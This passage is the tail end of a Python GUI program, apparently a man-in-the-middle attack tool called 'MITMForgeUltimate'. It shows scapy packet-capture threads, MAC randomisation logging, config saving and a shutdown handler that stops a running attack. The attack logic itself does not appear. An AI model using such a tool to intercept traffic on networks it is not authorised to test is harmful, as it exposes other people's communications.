        self.log(f"[+] Generated random MAC: {new_mac}", "info")

    def start_packet_capture(self):
        """Start packet capture with filter"""
        filter = self.pcap_filter.get()
        self.log(f"[+] Starting packet capture with filter: {filter}", "info")
        self.capture_running = True
        threading.Thread(target=self.run_packet_capture, args=(filter,), daemon=True).start()

    def run_packet_capture(self, filter):
        """Run packet capture in a thread"""
        try:
            sniff(prn=self.process_capture_packet, store=False, 
                  iface=self.iface, filter=filter, stop_filter=lambda x: not self.capture_running)
        except Exception as e:
            self.log(f"[!] Capture error: {e}", "error")

    def process_capture_packet(self, packet):
        """Process captured packets for tools tab"""
        self.tools_output.insert("end", packet.summary() + "\n")
        self.tools_output.see("end")

    def stop_packet_capture(self):
        """Stop packet capture"""
        self.capture_running = False
        self.log("[+] Stopped packet capture", "info")

    def save_interface(self):
        """Save selected interface to config"""
        self.iface = self.iface_menu.get()
        self.interface_label.configure(text=f"Interface: {self.iface}")
        self.config['interface'] = self.iface.name if hasattr(self.iface, 'name') else str(self.iface)
        self.save_config()
        self.log(f"[+] Saved interface: {self.iface}", "success")

    def apply_theme(self):
        """Apply selected theme"""
        theme = self.theme_menu.get().lower()
        ctk.set_appearance_mode(theme)
        self.save_config()
        self.log(f"[+] Changed theme to {theme}", "success")

    def apply_security_settings(self):
        """Apply security settings"""
        self.save_config()
        self.log("[+] Applied security settings", "success")

    def on_close(self):
        """Handle window close event"""
        if self.running:
            if messagebox.askokcancel("Quit", "Attack is running. Are you sure you want to quit?"):
                self.stop_attack()
                self.destroy()
        else:
            self.destroy()

if __name__ == "__main__":
    try:
        app = MITMForgeUltimate()
        app.mainloop()
    except Exception as e:
        print(f"Fatal error: {e}")
        # Attempt graceful shutdown if stop_attack exists
        try:
            if 'app' in locals() and hasattr(app, 'stop_attack'):
                app.stop_attack()
        except Exception as shutdown_error:
            print(f"Error during shutdown: {shutdown_error}")
        # Exit explicitly for PyInstaller standalone